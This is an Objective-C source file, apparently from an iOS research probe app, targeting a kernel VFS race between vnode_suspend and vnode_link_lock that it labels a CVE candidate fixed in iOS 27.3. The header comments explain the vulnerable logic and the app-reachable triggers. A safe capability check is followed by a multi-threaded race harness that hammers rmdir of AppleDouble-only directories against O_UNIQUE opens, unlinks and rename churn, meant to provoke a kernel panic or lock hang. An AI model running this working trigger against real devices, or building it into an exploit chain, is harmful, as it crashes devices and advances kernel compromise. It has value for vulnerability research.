// ProbeVNLink.m
//
// vnode_link_lock / vnode_suspend protocol probe -?CVE-2026-132409 candidate
// (iOS 27.3 VFS rework: VL_SUSPENDED wait in vnode_link_lock, stricter
//  vnode_suspend, vnode_drain_with_timeout, v_owner handling).
//
// 27.0.1 / 27.2 (vulnerable) vs 27.3 (fixed) in one sentence:
//   * old vnode_suspend() returned 0 (success) without setting VL_SUSPENDED
//     when v_owner was already non-NULL (drain/suspend owned by someone else);
//   * old vnode_link_lock() never looked at VL_SUSPENDED -?a thread that had
//     already passed namei() could still take the link lock + iocount on a
//     suspended vnode (vnode_hasmultipath via open(O_UNIQUE), unlink1, -?;
//   * 27.3 makes vnode_suspend return EBUSY on VL_SUSPENDED|VL_DRAIN|
//     VL_TERMINATE or v_owner != NULL, and makes vnode_link_lock sleep on
//     &vp->v_iocount ("vnode_link_lock_suspended") until resume().
//
// App-reachable trigger for vnode_suspend(): rmdir(2) on a directory that
// contains only "._*" entries returns ENOTEMPTY, then the kernel calls
// rmdir_remove_orphaned_appleDouble(), which does vnode_suspend(dir) ->
// VNOP_OPEN/VNOP_READDIR -> unlink1("._*") -> vnode_resume(dir).
//
// App-reachable trigger for vnode_link_lock() on the same vnode:
//   * open(dir, O_RDONLY | O_UNIQUE) -> namei() NAMEI_UNIQUE path ->
//     vnode_hasmultipath() -> vnode_link_lock(dir)   [unless the FS early-outs
//     directories without MNTK_DIR_HARDLINKS -?the capability probe says so]
//   * unlink(dir) / rename of the directory when the FS path is not batched.
//
// ProbeVNLink()      : safe, single-threaded capability check. Confirms the
//                      orphan-cleanup path is really taken on this volume and
//                      which O_UNIQUE behaviour applies to dirs/files.
// ProbeVNLinkRace()  : risky. Rebuilds a dir full of "._*" files in a loop and
//                      rmdir()s it while other threads hammer O_UNIQUE opens /
//                      unlink on the same path and O_UNIQUE open + rename/unlink
//                      churn on a regular file. A vnode lifetime bug shows up as
//                      a kernel panic or as a lock hang (watchdog STALL line).
//
// Everything happens inside the app's own Documents directory.

#import <Foundation/Foundation.h>
#import <pthread.h>
#import <unistd.h>
#import <fcntl.h>
#import <errno.h>
#import <limits.h>
#import <stdio.h>
#import <string.h>
#import <stdlib.h>
#import <stdatomic.h>
#import <sys/stat.h>
#import <time.h>
#import "ProbeLog.h"
#import "Probes.h"

#ifndef O_UNIQUE
#define O_UNIQUE 0x00002000
#endif
#ifndef ENOTCAPABLE
#define ENOTCAPABLE 93
#endif

// ---- shared helpers -------------------------------------------------------

static double vnl_now(void) {
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (double)ts.tv_sec + (double)ts.tv_nsec / 1e9;
}

static int vnl_create(const char *path, size_t bytes) {
    int fd = open(path, O_CREAT | O_RDWR | O_TRUNC, 0600);
    if (fd < 0) return -1;
    if (bytes) {
        char buf[64];
        memset(buf, 'A', sizeof buf);
        size_t off = 0;
        while (off < bytes) {
            size_t n = (bytes - off) < sizeof buf ? (bytes - off) : sizeof buf;
            if (write(fd, buf, n) != (ssize_t)n) break;
            off += n;
        }
    }
    close(fd);
    return 0;
}

static int vnl_fill_orphans(const char *dir, int count) {
    char p[PATH_MAX];
    for (int i = 0; i < count; i++) {
        snprintf(p, sizeof p, "%s/._f%03d", dir, i);
        if (vnl_create(p, 1) != 0) return -1;
    }
    return 0;
}

static void vnl_wipe_orphans(const char *dir, int count) {
    char p[PATH_MAX];
    for (int i = 0; i < count; i++) {
        snprintf(p, sizeof p, "%s/._f%03d", dir, i);
        unlink(p);
    }
    rmdir(dir);
}

// ---- safe capability probe ------------------------------------------------

void ProbeVNLink(void) {
    NSArray *docs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES);
    if (!docs.count) { [[ProbeLog shared] log:@"vnlink: no Documents"]; return; }
    NSString *base = [docs[0] stringByAppendingPathComponent:@"vnlink_cap"];
    NSFileManager *fm = [NSFileManager defaultManager];
    [fm removeItemAtPath:base error:nil];
    [fm createDirectoryAtPath:base withIntermediateDirectories:YES attributes:nil error:nil];

    const char *b = base.UTF8String;
    char dirA[PATH_MAX], dirB[PATH_MAX], dirC[PATH_MAX], fileF[PATH_MAX];
    snprintf(dirA, sizeof dirA, "%s/ad", b);
    snprintf(dirB, sizeof dirB, "%s/ctl", b);
    snprintf(dirC, sizeof dirC, "%s/uq", b);
    snprintf(fileF, sizeof fileF, "%s/f", b);

    // --- A: rmdir on a dir containing only "._*" files (orphan appleDouble cleanup)
    mkdir(dirA, 0700);
    vnl_fill_orphans(dirA, 4);
    errno = 0;
    double t0 = vnl_now();
    int rA = rmdir(dirA);
    double dtA = (vnl_now() - t0) * 1e6;
    int eA = errno;
    BOOL existsA = (access(dirA, F_OK) == 0);
    [[ProbeLog shared] log:@"vnlink: A orphan-rmdir -> ret=%d errno=%d(%s) exists=%d  (%.0f us)",
        rA, eA, strerror(eA), existsA ? 1 : 0, dtA];
    if (rA == 0 && !existsA) {
        [[ProbeLog shared] log:@"vnlink: A PATH HIT -?orphan appleDouble cleanup ran (vnode_suspend + unlink1 + retry rmdir)"];
    } else if (eA == ENOTEMPTY) {
        [[ProbeLog shared] log:@"vnlink: A NOT HIT -?rmdir returned ENOTEMPTY, appleDouble cleanup did not remove the files on this volume"];
    } else {
        [[ProbeLog shared] log:@"vnlink: A unexpected result -?inspect before racing"];
    }
    if (existsA) vnl_wipe_orphans(dirA, 4);

    // --- B: control -?normal file, rmdir must stay ENOTEMPTY
    mkdir(dirB, 0700);
    char nb[PATH_MAX];
    snprintf(nb, sizeof nb, "%s/normal.txt", dirB);
    vnl_create(nb, 1);
    errno = 0;
    int rB = rmdir(dirB);
    int eB = errno;
    [[ProbeLog shared] log:@"vnlink: B control-rmdir(normal file) -> ret=%d errno=%d(%s) (expect -1/66)",
        rB, eB, strerror(eB)];
    unlink(nb); rmdir(dirB);

    // --- C: O_UNIQUE capability on the directory
    //   fd returned  -> vnode_hasmultipath early-out for VDIR (no link_lock on dirs)
    //   ENOTCAPABLE  -> vnode_hasmultipath ran getattr + vnode_link_lock(dir)
    mkdir(dirC, 0700);
    errno = 0;
    int fdC = open(dirC, O_RDONLY | O_UNIQUE);
    int eC = errno;
    if (fdC >= 0) {
        [[ProbeLog shared] log:@"vnlink: C open(dir, O_UNIQUE) -> fd=%d (vnode_hasmultipath EARLY-OUT for VDIR; dir link_lock not reached by this route)", fdC];
        close(fdC);
    } else {
        [[ProbeLog shared] log:@"vnlink: C open(dir, O_UNIQUE) -> -1 errno=%d(%s)%s",
            eC, strerror(eC), eC == ENOTCAPABLE ? "  [ENOTCAPABLE = vnode_hasmultipath reached vnode_link_lock on the dir]" : ""];
    }
    rmdir(dirC);

    // --- D: O_UNIQUE on a regular file (always goes through vnode_link_lock)
    vnl_create(fileF, 1);
    errno = 0;
    int fdD = open(fileF, O_RDONLY | O_UNIQUE);
    int eD = errno;
    [[ProbeLog shared] log:@"vnlink: D open(file, O_UNIQUE) -> %s errno=%d(%s) (regular file: hasmultipath always takes vnode_link_lock)",
        fdD >= 0 ? "ok" : "-1", eD, strerror(eD)];
    if (fdD >= 0) close(fdD);

    [fm removeItemAtPath:base error:nil];
    [[ProbeLog shared] log:@"vnlink: capability done"];
}

// ---- risky race probe -----------------------------------------------------

#define VNL_ORPHANS       64
#define VNL_OPENERS       6
#define VNL_UNLINKERS     2
#define VNL_FILE_OPENERS  2
#define VNL_STALL_SECS    6
#define VNL_MAX_SECS      25
#define VNL_MAX_ROUNDS    6000

static char g_vnl_dir[PATH_MAX];
static char g_vnl_file[PATH_MAX];
static char g_vnl_file2[PATH_MAX];
static char g_vnl_parent[PATH_MAX];

static atomic_int g_vnl_stop;
static atomic_int g_vnl_rounds;
static atomic_int g_vnl_rmdir_ok;
static atomic_int g_vnl_rmdir_err;
static atomic_int g_vnl_rmdir_errno;
static atomic_int g_vnl_open_fd;
static atomic_int g_vnl_open_enotcap;
static atomic_int g_vnl_open_enoent;
static atomic_int g_vnl_open_other;
static atomic_int g_vnl_open_lasterr;
static atomic_int g_vnl_unlink_enoent;
static atomic_int g_vnl_unlink_eperm;
static atomic_int g_vnl_unlink_eisdir;
static atomic_int g_vnl_unlink_other;
static atomic_int g_vnl_unlink_lasterr;
static atomic_int g_vnl_file_ok;
static atomic_int g_vnl_file_err;
static atomic_int g_vnl_file_other;
static atomic_int g_vnl_racer_running;

static void *vnl_racer(void *arg) {
    (void)arg;
    atomic_store(&g_vnl_racer_running, 1);
    for (int r = 0; r < VNL_MAX_ROUNDS && !atomic_load(&g_vnl_stop); r++) {
        // The previous round's rmdir() removes the directory once the orphan
        // cleanup succeeds - recreate it before every round.
        mkdir(g_vnl_dir, 0700);
        vnl_fill_orphans(g_vnl_dir, VNL_ORPHANS);
        errno = 0;
        int rr = rmdir(g_vnl_dir);
        int ee = errno;
        if (rr == 0) {
            atomic_fetch_add(&g_vnl_rmdir_ok, 1);
        } else {
            atomic_fetch_add(&g_vnl_rmdir_err, 1);
            atomic_store(&g_vnl_rmdir_errno, ee);
            // rmdir did not take the orphan path (or lost a race): clear and retry
            vnl_wipe_orphans(g_vnl_dir, VNL_ORPHANS);
        }
        atomic_fetch_add(&g_vnl_rounds, 1);
    }
    atomic_store(&g_vnl_racer_running, 0);
    return NULL;
}

static void *vnl_opener(void *arg) {
    (void)arg;
    while (!atomic_load(&g_vnl_stop)) {
        errno = 0;
        int fd = open(g_vnl_dir, O_RDONLY | O_UNIQUE);
        if (fd >= 0) {
            atomic_fetch_add(&g_vnl_open_fd, 1);
            close(fd);
        } else {
            int e = errno;
            atomic_store(&g_vnl_open_lasterr, e);
            if (e == ENOTCAPABLE) atomic_fetch_add(&g_vnl_open_enotcap, 1);
            else if (e == ENOENT) atomic_fetch_add(&g_vnl_open_enoent, 1);
            else atomic_fetch_add(&g_vnl_open_other, 1);
        }
    }
    return NULL;
}

static void *vnl_unlinker(void *arg) {
    (void)arg;
    while (!atomic_load(&g_vnl_stop)) {
        errno = 0;
        int rr = unlink(g_vnl_dir);
        if (rr != 0) {
            int e = errno;
            atomic_store(&g_vnl_unlink_lasterr, e);
            if (e == ENOENT) atomic_fetch_add(&g_vnl_unlink_enoent, 1);
            else if (e == EPERM) atomic_fetch_add(&g_vnl_unlink_eperm, 1);
            else if (e == EISDIR) atomic_fetch_add(&g_vnl_unlink_eisdir, 1);
            else atomic_fetch_add(&g_vnl_unlink_other, 1);
        }
    }
    return NULL;
}

// Regular-file churn: O_UNIQUE open (vnode_link_lock) racing rename/unlink/create.
static void *vnl_file_opener(void *arg) {
    (void)arg;
    while (!atomic_load(&g_vnl_stop)) {
        errno = 0;
        int fd = open(g_vnl_file, O_RDONLY | O_UNIQUE);
        if (fd >= 0) { atomic_fetch_add(&g_vnl_file_ok, 1); close(fd); }
        else if (errno == ENOTCAPABLE) atomic_fetch_add(&g_vnl_file_err, 1);
        else if (errno != ENOENT) atomic_fetch_add(&g_vnl_file_other, 1);
    }
    return NULL;
}

static void *vnl_file_churn(void *arg) {
    (void)arg;
    while (!atomic_load(&g_vnl_stop)) {
        rename(g_vnl_file, g_vnl_file2);
        rename(g_vnl_file2, g_vnl_file);
        unlink(g_vnl_file);
        vnl_create(g_vnl_file, 1);
    }
    return NULL;
}

void ProbeVNLinkRace(void) {
    NSArray *docs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES);
    if (!docs.count) { [[ProbeLog shared] log:@"vnlink-race: no Documents"]; return; }
    NSString *base = [docs[0] stringByAppendingPathComponent:@"vnlink_race"];
    NSFileManager *fm = [NSFileManager defaultManager];
    [fm removeItemAtPath:base error:nil];
    [fm createDirectoryAtPath:base withIntermediateDirectories:YES attributes:nil error:nil];

    strlcpy(g_vnl_parent, base.UTF8String, sizeof g_vnl_parent);
    snprintf(g_vnl_dir, sizeof g_vnl_dir, "%s/d", g_vnl_parent);
    snprintf(g_vnl_file, sizeof g_vnl_file, "%s/f", g_vnl_parent);
    snprintf(g_vnl_file2, sizeof g_vnl_file2, "%s/f2", g_vnl_parent);
    mkdir(g_vnl_dir, 0700);
    vnl_create(g_vnl_file, 1);

    atomic_store(&g_vnl_stop, 0);
    atomic_store(&g_vnl_rounds, 0);
    atomic_store(&g_vnl_rmdir_ok, 0);
    atomic_store(&g_vnl_rmdir_err, 0);
    atomic_store(&g_vnl_rmdir_errno, 0);
    atomic_store(&g_vnl_open_fd, 0);
    atomic_store(&g_vnl_open_enotcap, 0);
    atomic_store(&g_vnl_open_enoent, 0);
    atomic_store(&g_vnl_open_other, 0);
    atomic_store(&g_vnl_open_lasterr, 0);
    atomic_store(&g_vnl_unlink_enoent, 0);
    atomic_store(&g_vnl_unlink_eperm, 0);
    atomic_store(&g_vnl_unlink_eisdir, 0);
    atomic_store(&g_vnl_unlink_other, 0);
    atomic_store(&g_vnl_unlink_lasterr, 0);
    atomic_store(&g_vnl_file_ok, 0);
    atomic_store(&g_vnl_file_err, 0);
    atomic_store(&g_vnl_file_other, 0);
    atomic_store(&g_vnl_racer_running, 0);

    [[ProbeLog shared] log:@"vnlink-race: start orphans=%d openers=%d unlinkers=%d file_openers=%d max=%ds",
        VNL_ORPHANS, VNL_OPENERS, VNL_UNLINKERS, VNL_FILE_OPENERS, VNL_MAX_SECS];

    pthread_t racer;
    pthread_t openers[VNL_OPENERS], unlinkers[VNL_UNLINKERS], fopeners[VNL_FILE_OPENERS], fchurn;
    int n_open = 0, n_unlink = 0, n_fopen = 0;
    pthread_create(&racer, NULL, vnl_racer, NULL);
    for (int i = 0; i < VNL_OPENERS; i++) if (pthread_create(&openers[i], NULL, vnl_opener, NULL) == 0) n_open++;
    for (int i = 0; i < VNL_UNLINKERS; i++) if (pthread_create(&unlinkers[i], NULL, vnl_unlinker, NULL) == 0) n_unlink++;
    for (int i = 0; i < VNL_FILE_OPENERS; i++) if (pthread_create(&fopeners[i], NULL, vnl_file_opener, NULL) == 0) n_fopen++;
    pthread_create(&fchurn, NULL, vnl_file_churn, NULL);
    [[ProbeLog shared] log:@"vnlink-race: threads racer=1 openers=%d unlinkers=%d file_openers=%d churn=1",
        n_open, n_unlink, n_fopen];

    int last = 0, stall = 0, tread = 0, ended_early = 0;
    for (int s = 0; s < VNL_MAX_SECS; s++) {
        sleep(1);
        int now = atomic_load(&g_vnl_rounds);
        tread = atomic_load(&g_vnl_racer_running);
        if (now == last) stall++; else stall = 0;
        last = now;
        if (s % 5 == 4 || stall >= 3) {
            [[ProbeLog shared] log:@"vnlink-race: t=%ds rounds=%d ok=%d err=%d(errno=%d) open{fd=%d,cap=%d,enoent=%d,other=%d,last=%d} unlink{enoent=%d,eperm=%d,eisdir=%d,other=%d,last=%d} file{ok=%d,other=%d} racer=%d stall=%d",
                s + 1, now,
                atomic_load(&g_vnl_rmdir_ok), atomic_load(&g_vnl_rmdir_err), atomic_load(&g_vnl_rmdir_errno),
                atomic_load(&g_vnl_open_fd), atomic_load(&g_vnl_open_enotcap), atomic_load(&g_vnl_open_enoent),
                atomic_load(&g_vnl_open_other), atomic_load(&g_vnl_open_lasterr),
                atomic_load(&g_vnl_unlink_enoent), atomic_load(&g_vnl_unlink_eperm),
                atomic_load(&g_vnl_unlink_eisdir), atomic_load(&g_vnl_unlink_other), atomic_load(&g_vnl_unlink_lasterr),
                atomic_load(&g_vnl_file_ok), atomic_load(&g_vnl_file_other), tread, stall];
        }
        if (tread == 0 && now >= VNL_MAX_ROUNDS) break;
        if (stall >= VNL_STALL_SECS) {
            [[ProbeLog shared] log:@"vnlink-race: STALL -?racer made no progress for %ds (possible vnode lock hang)", VNL_STALL_SECS];
            ended_early = 1;
            break;
        }
    }
    atomic_store(&g_vnl_stop, 1);
    if (!ended_early) {
        pthread_join(racer, NULL);
        for (int i = 0; i < n_open; i++) pthread_join(openers[i], NULL);
        for (int i = 0; i < n_unlink; i++) pthread_join(unlinkers[i], NULL);
        for (int i = 0; i < n_fopen; i++) pthread_join(fopeners[i], NULL);
        pthread_join(fchurn, NULL);
    } else {
        [[ProbeLog shared] log:@"vnlink-race: stall path -?not joining stuck threads; returning to queue"];
    }

    [[ProbeLog shared] log:@"vnlink-race: done rounds=%d rmdir_ok=%d rmdir_err=%d open{fd=%d,cap=%d,enoent=%d,other=%d} unlink{enoent=%d,eperm=%d,eisdir=%d,other=%d,last=%d} file{ok=%d,other=%d} early=%d",
        atomic_load(&g_vnl_rounds), atomic_load(&g_vnl_rmdir_ok), atomic_load(&g_vnl_rmdir_err),
        atomic_load(&g_vnl_open_fd), atomic_load(&g_vnl_open_enotcap), atomic_load(&g_vnl_open_enoent),
        atomic_load(&g_vnl_open_other),
        atomic_load(&g_vnl_unlink_enoent), atomic_load(&g_vnl_unlink_eperm),
        atomic_load(&g_vnl_unlink_eisdir), atomic_load(&g_vnl_unlink_other), atomic_load(&g_vnl_unlink_lasterr),
        atomic_load(&g_vnl_file_ok), atomic_load(&g_vnl_file_other), ended_early];
}
